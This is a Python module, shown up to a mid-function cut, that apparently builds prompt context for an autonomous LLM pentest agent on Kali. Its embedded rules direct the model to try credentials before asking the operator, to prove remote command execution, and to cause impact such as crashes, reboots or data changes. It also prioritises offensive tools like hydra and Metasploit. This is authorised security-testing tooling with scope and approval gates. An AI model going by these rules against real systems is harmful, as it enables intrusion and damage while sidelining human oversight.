from __future__ import annotations

import json
from dataclasses import asdict
from typing import Any

from agent.core.attack_paths import attack_surface_queue, compact_attack_paths, select_primary_control_path
from agent.core.models import Scope, ToolOutput
from agent.core.memory import build_memory_strategy, build_phase_memory, select_failure_observations, select_salient_observations
from agent.core.observation_packet import compact_observation_packet
from agent.core.phases import PHASE_ORDER, normalize_phase
from agent.core.policy import describe_mode, tool_mode_status
from agent.core.prompt_slimming import compact_findings_for_prompt
from agent.core.recap import build_session_recap
from agent.core.run_state import RunState, ToolObservation
from agent.core.skills import load_skill_memory
from agent.core.tool_discovery import compact_tool_inventory
from agent.core.tool_registry import ToolRegistry
from agent.core.work_orders import pending_discovery_work_orders, service_lifecycle_ledger, work_order_rows


MAX_PROMPT_OBSERVATION_SUMMARY_CHARS = 400
MAX_PROMPT_PARSED_FINDINGS = 5
MAX_PROMPT_ARTIFACT_PATHS = 3
MAX_TOOL_FEEDBACK_SUMMARY_CHARS = 520
MAX_TOOL_FEEDBACK_PARSED_FINDINGS = 6
MAX_TOOL_FEEDBACK_ARGUMENT_PREVIEW_CHARS = 180


def build_runtime_context(
    state: RunState,
    scope: Scope,
    registry: ToolRegistry,
    *,
    session_index: dict[str, Any] | None = None,
    kali_shell_state: dict[str, Any] | None = None,
    max_observations: int = 5,
    max_items: int = 8,
    max_steps: int | None = None,
    remaining_steps: int | None = None,
) -> dict[str, Any]:
    """Build the three-layer runtime context consumed by the LLM."""

    state.phase = normalize_phase(state.phase, default=state.phase)
    visible_tools = registry.list(include_hidden=False)
    open_services = [service for service in state.services if service.state == "open"]
    salient_observations = select_salient_observations(state, registry, state.phase, max_items=max_observations)
    failure_observations = select_failure_observations(state, registry, state.phase, max_items=max_observations)
    session_recap = build_session_recap(
        state,
        session_index=session_index,
        recent_observations=salient_observations,
        recent_failures=failure_observations,
        max_items=max_items,
    )
    kali_shell_workspace = _kali_shell_workspace(kali_shell_state, max_items=max_items)
    auto_skill_memory = load_skill_memory(state=state, max_skills=3)
    tool_policy = _tool_policy_rows(visible_tools, state.intent.mode)
    primary_control_path = select_primary_control_path(state, max_items=max_items)
    surface_queue = attack_surface_queue(state, max_items=max_items)
    budget_guard = _budget_guard(state, remaining_steps=remaining_steps)
    working_window = {
        "run": {
            "run_id": state.run_id,
            "goal": _run_goal(state),
            "mode": state.intent.mode,
            "planner": state.intent.planner,
            "phase": state.phase,
            "target_input_type": state.intent.target_input_type,
            "selected_target": state.selected_target,
            "target_selection_confirmed": state.target_selection_confirmed,
            "attack_surface_focus": state.attack_surface_focus or {},
            "attack_surface_selection_confirmed": state.attack_surface_selection_confirmed,
            "operator_control_strategy": state.operator_control_strategy or {},
            "operator_control_strategy_confirmed": state.operator_control_strategy_confirmed,
            "operator_l4_command": state.operator_l4_command or {},
            "operator_l4_command_confirmed": state.operator_l4_command_confirmed,
            "operator_impact_goal": state.operator_impact_goal or {},
            "operator_impact_goal_confirmed": state.operator_impact_goal_confirmed,
            "step_index": state.step_index,
            "llm_turn_count": state.llm_turn_count,
            "tool_exec_count": state.tool_exec_count,
            "step_budget": state.step_budget,
            "last_control_action": state.last_control_action,
            "last_control_reason": state.last_control_reason,
        },
        "scope": {
            "allowed_hosts": list(scope.allowed_hosts),
            "denied_hosts": list(scope.denied_hosts),
            "allow_subnet_targets": scope.allow_subnet_targets,
            "max_hosts_per_run": scope.max_hosts_per_run,
        },
        "risk_mode_policy": {
            "mode": state.intent.mode,
            "description": describe_mode(state.intent.mode),
            "operator_confirmation_status": (
                "Confirmation gates are evaluated by policy at execution time. "
                "A confirmation can approve a gate only when the current mode already permits the tool class."
            ),
            "tool_groups": _tool_policy_groups(tool_policy),
            "blocked_tool_ids": [
                row["id"] for row in tool_policy if row["mode_status"] == "blocked_by_mode"
            ],
            "gate_tool_ids": [
                row["id"] for row in tool_policy if row["mode_status"] == "requires_human_gate"
            ],
            "callable_tool_ids": [
                row["id"] for row in tool_policy if row["mode_status"] == "callable"
            ],
            "replanning_rule": (
                "If a tool is blocked_by_mode, do not request it again in this run mode. "
                "Use another callable tool, request a phase-appropriate report, or explain the mode change needed."
            ),
        },
        "attack_chain": {
            "current_phase": state.phase,
            "available_next_phases": _next_phases(state.phase),
            "success_levels": asdict(state.summary),
            "coverage_gaps": _coverage_gaps(state),
            "work_orders": work_order_rows(state, max_items=max_items),
            "service_lifecycle_ledger": service_lifecycle_ledger(state, max_items=max_items),
            "ttp_playbooks": _ttp_playbooks(),
            "agent_role_workflow": _agent_role_workflow(),
        },
        "attack_path_manager": {
            "kind": "structured_path_retry_manager_v1",
            "callable": False,
            "not_a_tool": True,
            "access_rule": (
                "This object is runtime context, not a function/tool name. Do not call attack_path_manager. "
                "Use resource_read(netsec://current-context) for state detail, then tool_search/tool_detail/tool_call "
                "or a visible registered tool for actions."
            ),
            "purpose": (
                "Track tried attack paths, repeated failures, no-progress loops, and when to switch paths. "
                "The LLM still chooses callable tools, but should read this manager to avoid repeating exhausted paths."
            ),
            "autonomy_rule": (
                "Before asking the operator for missing credentials or permission, try policy-allowed anonymous, "
                "default, and configured credential candidates through registered tools. In full_lab, registered "
                "exploit, credential, and session tools inside authorized scope are allowed by policy and should be "
                "audited rather than treated as missing permission."
            ),
            "retry_rule": (
                "Do not repeat a path marked exhausted unless a materially new parameter, credential, payload, "
                "or service finding is available. Prefer another active path or report the blocker."
            ),
            "credential_rule": (
                "Use credential_candidate_query to discover bounded credential references. Pass credential_id or "
                "password_ref to registered credential-capable tools; do not invent passwords and do not ask the "
                "operator until bounded candidates are exhausted or the needed configured secret is absent."
            ),
            "credential_candidate_status": _credential_candidate_status(state),
            "paths": compact_attack_paths(state, max_items=max_items),
            "attack_surface_queue": surface_queue,
            "attack_work_orders": work_order_rows(state, max_items=max_items),
            "attack_surface_focus": state.attack_surface_focus or {},
            "attack_surface_focus_rule": (
                "If attack_surface_focus is set, keep validation/RCE/impact attempts on that selected surface until it is exhausted, "
                "the operator changes focus, or a tool result proves it is blocked by a missing external fact. "
                "Use other surfaces only for low-risk context or after the selected path has a clear blocker. "
                "After focus selection, first prove an exploitable channel or command primitive on this surface before asking for post-primitive direction or L5 objective."
            ),
            "channel_confirmation_rule": (
                "Post-L3 work has a channel-confirmation step: prove the selected vulnerability/service can actually execute, return output, read back proof, "
                "or produce target-origin callback/impact evidence. This proof is generic and LLM-driven: inspect local tools/source, create artifacts, run listeners, "
                "trigger the candidate path, and observe logs/readback before claiming command primitive, L4, or L5."
            ),
            "operator_control_strategy": state.operator_control_strategy or {},
            "operator_control_strategy_rule": (
                "If set, use this operator decision only after a command primitive or feedback-capable control path has already been proven. "
                "It chooses the post-primitive direction: pursue feedback-capable L4, move directly to L5 impact, or make one short L4 attempt before L5. "
                "It is visible guidance, not a hidden state flag."
            ),
            "operator_l4_command": state.operator_l4_command or {},
            "operator_l4_command_rule": (
                "If set, execute the exact operator-requested command through the established feedback-capable L4 session/control channel. "
                "Return target-side stdout/stderr/session output to the operator. Do not substitute a Kali-local command, do not change the command, "
                "and do not treat it as L5 impact unless the operator separately selected an L5 objective."
            ),
            "operator_impact_goal": state.operator_impact_goal or {},
            "operator_impact_goal_rule": (
                "If set, use the established session/control channel or command primitive to pursue this selected L5 objective, "
                "with before/after evidence and current mode/scope/gate constraints."
            ),
            "primary_control_path": primary_control_path,
            "active_control_proof_attempts": _active_control_proof_attempts(state, max_items=max_items),
            "budget_guard": budget_guard,
            "proof_preference": (
                "Separate evidence layers: command primitive, L4 control channel, and L5 impact. Prefer a real session or Kali-initiated remote command output for L4. "
                "If the exploit is blind, use a target-readable proof file or OOB callback/listener to prove a command primitive. In full_lab, a proven command primitive can be used for L5 impact even when no persistent session exists."
            ),
        },
        "kali_shell_workspace": kali_shell_workspace,
        "control_proof_sequence": (
            primary_control_path.get("control_proof_sequence")
            if isinstance(primary_control_path, dict)
            else []
        ),
        "tool_surface_design": {
            "kind": "capability_level_kali_tool_service",
            "protocol": "MCP tools/list and tools/call are the primary Agent tool path. The main loop may expose only bootstrap tools (tool_search/tool_detail/resource_read/prompt_get/tool_call); registered Kali tools remain available through tool_call.",
            "guidance": [
                "When only MCP bootstrap tools are visible, search capabilities with tool_search, load exact schema with tool_detail when needed, then execute through tool_call using tool_id and arguments.",
                "Prefer capability-level adapters such as nmap_scan and metasploit_module_run/options/workspace_state when they fit.",
                "For efficient discovery, rustscan_fast_ports and masscan_fast_ports may identify open ports quickly when policy permits, but they are fast finders only. Follow them with nmap_scan/nmap_service_scan service_version for the discovered ports and explicit HTTP/HTTPS fingerprinting per host:port before final reports or attack-surface selection.",
                "Use kali_bash_exec/status/kill as the persistent Kali operator shell for dependency installation, helper scripts, payload wrappers, listeners, PoC iteration, and before/after target proof.",
                "When proof work needs concurrency, split listener, trigger, and observer roles into separate kali_bash_exec sessions or background jobs, keep session_id values distinct, and use kali_bash_status to inspect live log tails before retrying.",
                "For Python dependencies on Kali, prefer the project virtualenv: .venv/bin/python -m pip install ...; do not stop solely because system Python reports externally-managed-environment.",
                "For WinRM L4 proof, prefer non-interactive command output via netexec_protocol_enum command, target_shell_command, or kali_bash_exec rather than interactive evil-winrm banners.",
                "For L4 proof, prefer Kali-initiated remote command feedback over blind callback: session command output, non-interactive exec output, target file read, or target service proof checked from Kali. Use OOB callbacks to prove a blind command primitive when stdout/session is unavailable.",
                "After a validated exploit path fails to create a session, close a minimal proof loop before broad pivots: inspect reliable local source/schema, write a helper artifact, run it, then inspect session/workspace/listener/log/readback evidence.",
                "Use local_shell_command only for simple one-shot Kali commands when persistence/background job handling is unnecessary.",
                "Use local_file_read/list/write_artifact instead of shell redirection or cat/echo when working with files.",
                "Use target_shell_command when explicit target metadata helps produce in-scope hard evidence and impact evidence. It can run installed Kali tools, Python helpers, or shell-style command strings; risk is controlled by mode/gate/audit rather than by hiding command capability.",
                "Do not claim L4 from credential validity, banners, timeout output, written notes, or blind OOB callbacks alone. L4 needs a real session, remote command output, or target-readable proof read back from Kali.",
                "Do not claim L5 from exploit attempt text. L5 needs explicit target impact evidence such as service stop/crash, reboot/shutdown, data/file impact, or before/after target-state change verified from Kali. L5 may be reached through a blind command primitive even if L4 session/control is false.",
                "If exploit attempts already failed to produce a session, pivot to remote command output, a target-readable proof file, or OOB callback command primitive before repeating another similar session payload.",
                "Use tool_inventory_query to inspect installed or unregistered Kali capabilities when the current registry seems insufficient.",
                "Use credential_candidate_query before concluding that a Windows, SMB, WinRM, RDP, HTTP, or web-auth path requires operator-provided credentials.",
                "Use tool_registration_enable only for known reviewed templates; unknown binaries require a proposal and developer review.",
                "Resources and prompts are available through the same MCP service for current context, session, skills, and tool inventory.",
            ],
        },
        "compact_summary": _compact_summary(state, open_services, max_items=max_items),
        "phase_memory": {state.phase: build_phase_memory(state, state.phase, max_items=max_items)},
        "state": {
            "candidates": [asdict(candidate) for candidate in state.candidates[:max_items]],
            "services": [asdict(service) for service in open_services[:max_items]],
            "hypotheses": [asdict(hypothesis) for hypothesis in state.hypotheses[:max_items]],
            "service_judgements": [asdict(judgement) for judgement in state.service_judgements[:max_items]],
            "model_evidence_judgements": [asdict(judgement) for judgement in state.model_evidence_judgements[-max_items:]],
            "recommended_skills": _skill_recommendation_rows(state.recommended_skills, max_items=max_items),
            "next_actions_from_observer": list(state.next_actions),
            "attack_paths": compact_attack_paths(state, max_items=max_items),
            "active_control_proof_attempts": _active_control_proof_attempts(state, max_items=max_items),
            "attack_surface_queue": surface_queue,
            "phase_memory": dict(state.phase_memory),
            "gates": [asdict(gate) for gate in state.gates[-max_items:]],
        },
        "recent_observations": [summarize_observation(observation) for observation in salient_observations],
        "recent_failures": [summarize_observation(observation) for observation in failure_observations],
        "available_tools": [
            {
                "id": tool.id,
                "category": tool.category,
                "phases": list(tool.phases),
                "risk_level": tool.risk_level,
                "required_mode": row["required_mode"],
                "mode_status": row["mode_status"],
                "mode_status_reason": row["mode_status_reason"],
                "requires_human_gate": tool.requires_human_gate,
                "notes": tool.notes,
                "retry_strategies": list(tool.retry_strategies),
            }
            for tool, row in zip(visible_tools, tool_policy, strict=True)
        ],
        "available_unregistered_tools": compact_tool_inventory(registry).get("available_unregistered", []),
        "auto_skill_memory": auto_skill_memory,
        "loaded_skills": list(state.loaded_skills),
        "response_contract": {
            "preferred": "Return exactly one useful function call when another tool action is needed.",
            "no_tool_call": (
                "If no tool should run, return JSON with action equal to one of "
                "continue, phase_change, request_human_gate, report, stop."
            ),
            "safety": "Do not request actions outside allowed scope or current risk mode.",
            "phase_transition_hint": _phase_transition_hint(state.phase, state.intent.mode),
            "mode_completion_target": _mode_completion_target(state),
            "budget": {
                "max_llm_turns": max_steps,
                "remaining_steps": remaining_steps,
                "guard": budget_guard,
            },
            "phase_memory_hint": build_phase_memory(state, state.phase, max_items=max_items),
            "control_schema": {
                "continue": {"reason": "string"},
                "phase_change": {"reason": "string", "next_phase": "string"},
                "request_human_gate": {
                    "reason": "string",
                    "tool_id": "string",
                    "risk_level": "string",
                    "target": "string",
                },
                "report": {"reason": "string"},
                "stop": {"reason": "string"},
                "hypotheses": [
                    {
                        "id": "string",
                        "target": "string",
                        "service": "string",
                        "title": "string",
                        "cve": "optional string",
                        "severity": "string",
                        "rationale": "short evidence-based explanation",
                        "evidence": ["short evidence snippets"],
                        "status": "hypothesis|validation_evidence_seen|validated|confirmed",
                    }
                ],
                "service_judgements": [
                    {
                        "id": "string",
                        "target": "string",
                        "port": "integer optional",
                        "protocol": "tcp|udp",
                        "service": "string",
                        "status": "hypothesis_queued|no_clear_hypothesis|needs_more_fingerprint|ruled_out",
                        "rationale": "short evidence-based L2 judgement for this observed service",
                        "evidence": ["short evidence snippets"],
                        "recommended_next_goal": "next L2/L3 step for this service, if any",
                    }
                ],
                "evidence_judgements": [
                    {
                        "id": "stable short id",
                        "level": "command_primitive|l4_control|l5_impact",
                        "status": "achieved|insufficient|not_achieved",
                        "target": "selected target host/IP",
                        "service": "tcp:port or service, if relevant",
                        "cve": "optional CVE id",
                        "summary": "one sentence explaining the proof level judgement",
                        "evidence": ["short concrete evidence snippets from tool output or artifact"],
                        "evidence_refs": ["tool:<tool_id> or raw artifact path"],
                        "evidence_source": "target_origin_callback|target_command_output|target_readback|metasploit_session|before_after_state_change|operator_visual_confirmation|other",
                        "target_side_evidence": "boolean; true only for target-origin/target-side proof, real session, before/after target state, or operator visual confirmation",
                        "confidence": "high|medium|low",
                    }
                ],
            },
            "tool_inventory_policy": (
                "If registered tools are exposed directly, call only tools whose mode_status is callable or requires_human_gate. "
                "If only MCP bootstrap tools are exposed, use tool_search/tool_detail first and execute registered tools through tool_call. "
                "Do not call blocked_by_mode tools again. Prefer capability-level adapters over narrow presets when useful. "
                "If an installed-but-unregistered tool would help, first call tool_inventory_query. "
                "If a known reviewed template exists, call tool_registration_enable; the newly enabled tool will appear on the next turn. "
                "If no template exists, call tool_registration_propose and wait for developer review instead of inventing a raw command. "
                "Use kali_bash_exec for Kali-side setup, dependency installation, helper scripts, payload wrappers, listeners, pipelines, and target-facing commands launched from Kali when useful. "
                "Use the project .venv for pip installs on Kali. "
                "For WinRM control proof, prefer netexec winrm command execution or equivalent non-interactive output over interactive shell banners. "
                "For blind exploit proof, prefer target-readable marker files before OOB callbacks when the target exposes a readable surface. "
                "Use local_shell_command only for short one-shot commands. "
                "Use target_shell_command for scoped target proof, RCE/control, or impact commands when explicit target metadata helps; do not conclude a capability is unavailable just because a narrower adapter failed."
            ),
            "skill_policy": (
                "Use auto_skill_memory, recommended_skills, and loaded_skills as reasoning memory only. "
                "Prefer skill_search before skill_load when a prior run may help, and prefer the top recommended skill when it fits the current evidence. "
                "Do not replay target identifiers or high-risk steps without fresh evidence and gates."
            ),
        },
    }
    return {
        "kind": "three_layer_runtime_context_v1",
        "stable_prefix": _stable_prefix(state, scope, registry),
        "session_recap": session_recap,
        "working_window": working_window,
    }


def build_decision_context(
    state: RunState,
    scope: Scope,
    registry: ToolRegistry,
    kali_shell_state: dict[str, Any] | None = None,
    max_observations: int = 5,
    max_items: int = 8,
    max_steps: int | None = None,
    remaining_steps: int | None = None,
) -> dict[str, Any]:
    """Backward-compatible alias for callers that still expect the old name."""

    return build_runtime_context(
        state,
        scope,
        registry,
        max_observations=max_observations,
        max_items=max_items,
        kali_shell_state=kali_shell_state,
        max_steps=max_steps,
        remaining_steps=remaining_steps,
    )


def prompt_context_from_runtime(context: dict[str, Any]) -> dict[str, Any]:
    """Return the slim dynamic context sent to the LLM after the cacheable prefix.

    The full runtime context is still persisted for replay/resume. This view is
    intentionally smaller and omits stable/static material that should live in a
    cacheable prefix message or in function tool schemas.
    """

    working = dict(context.get("working_window") or {})
    detailed_tools = working.pop("available_tools", []) if isinstance(working.get("available_tools"), list) else []
    working["tool_index"] = [
        {
            "id": str(tool.get("id") or ""),
            "mode_status": str(tool.get("mode_status") or ""),
        }
        for tool in detailed_tools
        if isinstance(tool, dict) and tool.get("id")
    ]
    _slim_working_window(working)
    if isinstance(working.get("recent_observations"), list):
        working["recent_observations"] = [_slim_prompt_observation(item) for item in working["recent_observations"]]
    if isinstance(working.get("recent_failures"), list):
        working["recent_failures"] = [_slim_prompt_observation(item) for item in working["recent_failures"]]
    if isinstance(working.get("response_contract"), dict):
        working["response_contract"] = _slim_response_contract(working["response_contract"])
    return {
        "kind": "runtime_context_delta_v1",
        "session_recap": context.get("session_recap") if isinstance(context.get("session_recap"), dict) else {},
        "working_window": working,
    }


def prompt_delta_from_runtime(context: dict[str, Any]) -> dict[str, Any]:
    """Return an append-only, cache-friendly runtime delta.

    This is intentionally much smaller than ``prompt_context_from_runtime``.
    The model gets enough current state to keep moving, plus stable resource
    pointers it can explicitly read when detail is needed. Large state,
    evidence, and transcript content stay in SessionStore/MCP resources.
    """

    working = context.get("working_window") if isinstance(context.get("working_window"), dict) else {}
    run = working.get("run") if isinstance(working.get("run"), dict) else {}
    state = working.get("state") if isinstance(working.get("state"), dict) else {}
    compact_summary = working.get("compact_summary") if isinstance(working.get("compact_summary"), dict) else {}
    attack_chain = working.get("attack_chain") if isinstance(working.get("attack_chain"), dict) else {}
    risk_mode = working.get("risk_mode_policy") if isinstance(working.get("risk_mode_policy"), dict) else {}
    response_contract = working.get("response_contract") if isinstance(working.get("response_contract"), dict) else {}
    recent_observations = working.get("recent_observations") if isinstance(working.get("recent_observations"), list) else []
    recent_failures = working.get("recent_failures") if isinstance(working.get("recent_failures"), list) else []
    services = state.get("services") if isinstance(state.get("services"), list) else []
    hypotheses = state.get("hypotheses") if isinstance(state.get("hypotheses"), list) else []
    service_judgements = state.get("service_judgements") if isinstance(state.get("service_judgements"), list) else []
    model_evidence_judgements = state.get("model_evidence_judgements") if isinstance(state.get("model_evidence_judgements"), list) else []
    attack_paths = state.get("attack_paths") if isinstance(state.get("attack_paths"), list) else []
    attack_surfaces = state.get("attack_surface_queue") if isinstance(state.get("attack_surface_queue"), list) else []
    recommended_skills = state.get("recommended_skills") if isinstance(state.get("recommended_skills"), list) else []
    attack_path_manager = working.get("attack_path_manager") if isinstance(working.get("attack_path_manager"), dict) else {}
    tool_index = working.get("tool_index") if isinstance(working.get("tool_index"), list) else []
    if not tool_index:
        detailed_tools = working.get("available_tools") if isinstance(working.get("available_tools"), list) else []
        tool_index = [
            {
                "id": str(tool.get("id") or ""),
                "mode_status": str(tool.get("mode_status") or ""),
            }
            for tool in detailed_tools
            if isinstance(tool, dict) and tool.get("id")
        ]

    tool_index_sample = _prioritized_tool_index_sample(
        tool_index,
        run=run,
        latest_findings=recent_observations + recent_failures,
    )
    shell_workspace = working.get("kali_shell_workspace") if isinstance(working.get("kali_shell_workspace"), dict) else None
    if isinstance(shell_workspace, dict):
        shell_workspace = dict(shell_workspace)
        _slim_kali_shell_workspace(shell_workspace)

    return {
        "kind": "append_only_runtime_delta_v1",
        "cache_strategy": {
            "layout": "stable_prefix_plus_append_only_suffix",
            "detail_loading": "Use resource_read for large state/evidence and tool_detail for exact schemas.",
            "large_outputs": "Raw output is in artifacts; prompt receives summaries and paths only.",
        },
        "state_pointer": {
            "resource_uri": "netsec://current-context",
            "session_uri": "netsec://current-session",
            "tool_inventory_uri": "netsec://tool-inventory",
            "skills_uri": "netsec://skills",
            "run_id": str(run.get("run_id") or ""),
            "state_version": int(run.get("step_index") or 0),
            "llm_turn_count": int(run.get("llm_turn_count") or 0),
        },
        "run": {
            "mode": run.get("mode"),
            "phase": run.get("phase"),
            "selected_target": run.get("selected_target"),
            "step_index": run.get("step_index"),
            "llm_turn_count": run.get("llm_turn_count"),
            "tool_exec_count": run.get("tool_exec_count"),
            "attack_surface_focus": _slim_attack_surface_focus(
                run.get("attack_surface_focus") if isinstance(run.get("attack_surface_focus"), dict) else {}
            ),
            "attack_surface_selection_confirmed": bool(run.get("attack_surface_selection_confirmed")),
            "operator_control_strategy": _slim_operator_decision(
                run.get("operator_control_strategy") if isinstance(run.get("operator_control_strategy"), dict) else {}
            ),
            "operator_control_strategy_confirmed": bool(run.get("operator_control_strategy_confirmed")),
            "operator_l4_command": _slim_operator_decision(
                run.get("operator_l4_command") if isinstance(run.get("operator_l4_command"), dict) else {}
            ),
            "operator_l4_command_confirmed": bool(run.get("operator_l4_command_confirmed")),
            "operator_impact_goal": _slim_operator_decision(
                run.get("operator_impact_goal") if isinstance(run.get("operator_impact_goal"), dict) else {}
            ),
            "operator_impact_goal_confirmed": bool(run.get("operator_impact_goal_confirmed")),
            "last_control_action": run.get("last_control_action"),
            "last_control_reason": str(run.get("last_control_reason") or "")[:300],
        },
        "budget": response_contract.get("budget") if isinstance(response_contract.get("budget"), dict) else {},
        "success_levels": attack_chain.get("success_levels") if isinstance(attack_chain.get("success_levels"), dict) else {},
        "mode_target": response_contract.get("mode_completion_target"),
        "next_actions": list(working.get("next_actions_from_observer") or compact_summary.get("next_actions") or [])[:6],
        "coverage_gaps": list(attack_chain.get("coverage_gaps") or compact_summary.get("coverage_gaps") or [])[:6],
        "proof_rules": {
            "fast_discovery_followup": (
                "rustscan/masscan are fast port finders; follow with nmap service_version and per-port HTTP fingerprints before branch selection."
            ),
            "channel_confirmation": (
                "After L3 focus selection, first prove an exploitable channel or command primitive on that surface before post-primitive direction or L5 goal selection."
            ),
            "post_primitive_direction": (
                "Choose feedback-capable L4 vs direct L5 only after command primitive or L4 proof exists."
            ),
            "l4_operator_command": (
                "If the operator chooses feedback-capable L4 and L4 exists, ask for/obey the operator L4 command and return target-side output before moving on."
            ),
            "llm_evidence_judge": (
                "When recent tool output or raw artifact evidence proves command primitive, feedback-capable L4, or L5 impact, return a compact control JSON with evidence_judgements. "
                "Do not wait for a tool-specific parser. If evidence is insufficient, say so and continue the exact proof-loop stage."
            ),
        },
        "primary_control_path": _slim_primary_control_path(
            attack_path_manager.get("primary_control_path") if isinstance(attack_path_manager.get("primary_control_path"), dict) else {}
        ),
        "control_proof_sequence": (
            [
                _compact_prompt_text(item, limit=180)
                for item in list(attack_path_manager.get("primary_control_path").get("control_proof_sequence") or [])[:4]
            ]
            if isinstance(attack_path_manager.get("primary_control_path"), dict)
            else []
        ),
        "focused_channel_playbook": (
            [
                _compact_prompt_text(item, limit=220)
                for item in list(attack_path_manager.get("primary_control_path").get("control_proof_sequence") or [])[:4]
            ]
            if run.get("phase") in {"rce_confirmation", "impact_validation"}
            and isinstance(attack_path_manager.get("primary_control_path"), dict)
            and bool(attack_path_manager.get("primary_control_path").get("active"))
            else []
        ),
        "budget_guard": attack_path_manager.get("budget_guard") if isinstance(attack_path_manager.get("budget_guard"), dict) else {},
        "active_control_proof_attempts": [
            _slim_control_proof_attempt(item)
            for item in list(attack_path_manager.get("active_control_proof_attempts") or [])[:2]
            if isinstance(item, dict)
        ],
        "open_services": _slim_services_for_delta(services),
        "hypotheses": _slim_hypotheses_for_delta(hypotheses),
        "service_judgements": _slim_service_judgements_for_delta(service_judgements),
        "model_evidence_judgements": _slim_model_evidence_judgements_for_delta(model_evidence_judgements),
        "attack_surface_queue": _slim_attack_surfaces_for_delta(attack_surfaces),
        "attack_surface_focus": _slim_attack_surface_focus(
            attack_path_manager.get("attack_surface_focus") if isinstance(attack_path_manager.get("attack_surface_focus"), dict) else {}
        ),
        "operator_control_strategy": _slim_operator_decision(
            attack_path_manager.get("operator_control_strategy") if isinstance(attack_path_manager.get("operator_control_strategy"), dict) else {}
        ),
        "operator_l4_command": _slim_operator_decision(
            attack_path_manager.get("operator_l4_command") if isinstance(attack_path_manager.get("operator_l4_command"), dict) else {}
        ),
        "operator_impact_goal": _slim_operator_decision(
            attack_path_manager.get("operator_impact_goal") if isinstance(attack_path_manager.get("operator_impact_goal"), dict) else {}
        ),
        "attack_paths": _slim_attack_paths_for_delta(attack_paths),
        "latest_observations": [_slim_prompt_observation(item) for item in recent_observations[-3:]],
        "latest_failures": [_slim_prompt_observation(item) for item in recent_failures[-3:]],
        "tool_policy": {
            "callable_sample": list(risk_mode.get("callable_tool_ids") or [])[:16],
            "gate_sample": list(risk_mode.get("gate_tool_ids") or [])[:12],
            "blocked_sample": list(risk_mode.get("blocked_tool_ids") or [])[:12],
            "tool_index_sample": tool_index_sample,
        },
        "skill_memory": {
            "recommended": _skill_delta_rows(recommended_skills),
            "loaded": list(working.get("loaded_skills") or [])[:4],
        },
        "kali_shell_workspace": shell_workspace,
        "operator_rule": (
            "Choose the next step from this delta. If detail is missing, use resource_read, tool_search, "
            "tool_detail, skill_search, or skill_load rather than asking the operator prematurely."
        ),
    }


def _prioritized_tool_index_sample(
    tool_index: list[Any],
    *,
    run: dict[str, Any],
    latest_findings: list[Any],
    limit: int = 30,
) -> list[dict[str, Any]]:
    rows = [dict(item) for item in tool_index if isinstance(item, dict) and item.get("id")]
    if not rows:
        return []
    mentioned: set[str] = set()
    for item in latest_findings:
        if not isinstance(item, dict):
            continue
        for finding in item.get("parsed_findings") or []:
            if isinstance(finding, dict):
                tool_id = str(finding.get("tool_id") or "")
                if tool_id:
                    mentioned.add(tool_id)
                spec = finding.get("tool_spec")
                if isinstance(spec, dict) and spec.get("id"):
                    mentioned.add(str(spec["id"]))

    phase = str(run.get("phase") or "")
    priority_keywords = (
        "kali_bash",
        "target_shell",
        "local_shell",
        "credential",
        "metasploit_session",
        "metasploit_exploit",
        "metasploit_module_run",
        "netexec",
        "evil_winrm",
        "xfreerdp",
        "hydra",
        "rustscan",
        "masscan",
        "nmap_scan",
        "nmap_service_scan",
        "httpx",
        "whatweb",
        "curl_http",
    )

    def score(row: dict[str, Any], index: int) -> tuple[int, int]:
        tool_id = str(row.get("id") or "")
        mode_status = str(row.get("mode_status") or "")
        value = 0
        if tool_id in mentioned:
            value += 100
        if mode_status == "callable":
            value += 30
        elif mode_status == "requires_human_gate":
            value += 20
        if any(keyword in tool_id for keyword in priority_keywords):
            value += 24
        if phase in {"rce_confirmation", "impact_validation", "validation"} and any(
            keyword in tool_id for keyword in ("bash", "shell", "session", "winrm", "rdp", "smb", "metasploit", "netexec")
        ):
            value += 18
        return (-value, index)

    ranked = sorted(enumerate(rows), key=lambda pair: score(pair[1], pair[0]))
    selected = [row for _, row in ranked[:limit]]
    return selected


def _slim_services_for_delta(services: list[Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for service in services[:10]:
        if not isinstance(service, dict):
            continue
        rows.append(
            {
                "host": service.get("host"),
                "port": service.get("port"),
                "protocol": service.get("protocol"),
                "service": service.get("service"),
                "product": service.get("product"),
                "version": service.get("version"),
                "banner": str(service.get("banner") or "")[:120],
            }
        )
    return rows


def _slim_hypotheses_for_delta(hypotheses: list[Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for hypothesis in hypotheses[:8]:
        if not isinstance(hypothesis, dict):
            continue
        rows.append(
            {
                "id": hypothesis.get("id"),
                "service": hypothesis.get("service"),
                "title": str(hypothesis.get("title") or "")[:180],
                "cve": hypothesis.get("cve"),
                "severity": hypothesis.get("severity"),
                "status": hypothesis.get("status"),
            }
        )
    return rows


def _slim_service_judgements_for_delta(judgements: list[Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for judgement in judgements[:12]:
        if not isinstance(judgement, dict):
            continue
        rows.append(
            {
                "id": judgement.get("id"),
                "target": judgement.get("target"),
                "port": judgement.get("port"),
                "protocol": judgement.get("protocol"),
                "service": judgement.get("service"),
                "status": judgement.get("status"),
                "rationale": _compact_prompt_text(judgement.get("rationale") or "", limit=160),
                "recommended_next_goal": _compact_prompt_text(judgement.get("recommended_next_goal") or "", limit=160),
            }
        )
    return rows


def _slim_model_evidence_judgements_for_delta(judgements: list[Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for judgement in judgements[-8:]:
        if not isinstance(judgement, dict):
            continue
        rows.append(
            {
                "id": judgement.get("id"),
                "level": judgement.get("level"),
                "status": judgement.get("status"),
                "accepted": bool(judgement.get("accepted")),
                "target": judgement.get("target"),
                "service": judgement.get("service"),
                "cve": judgement.get("cve"),
                "summary": _compact_prompt_text(judgement.get("summary") or "", limit=180),
                "evidence_source": judgement.get("evidence_source"),
                "target_side_evidence": bool(judgement.get("target_side_evidence")),
                "evidence_refs": list(judgement.get("evidence_refs") or [])[:3],
                "rejection_reason": _compact_prompt_text(judgement.get("rejection_reason") or "", limit=180),
            }
        )
    return rows


def _slim_attack_paths_for_delta(paths: list[Any]) -> list[dict[str, Any]]:
    rows: list[dict[str, Any]] = []
    for path in paths[:5]:
        if not isinstance(path, dict):
            continue
        rows.append(
            {
                "id": path.get("id"),
                "family": path.get("family"),
                "service": path.get("service"),
                "status": path.get("status"),
                "attempts": path.get("attempts"),
                "remaining_retry_budget": path.get("remaining_retry_budget"),
                "last_tool_id": path.get("last_tool_id"),
                "last_failure_category": path.get("last_failure_category"),
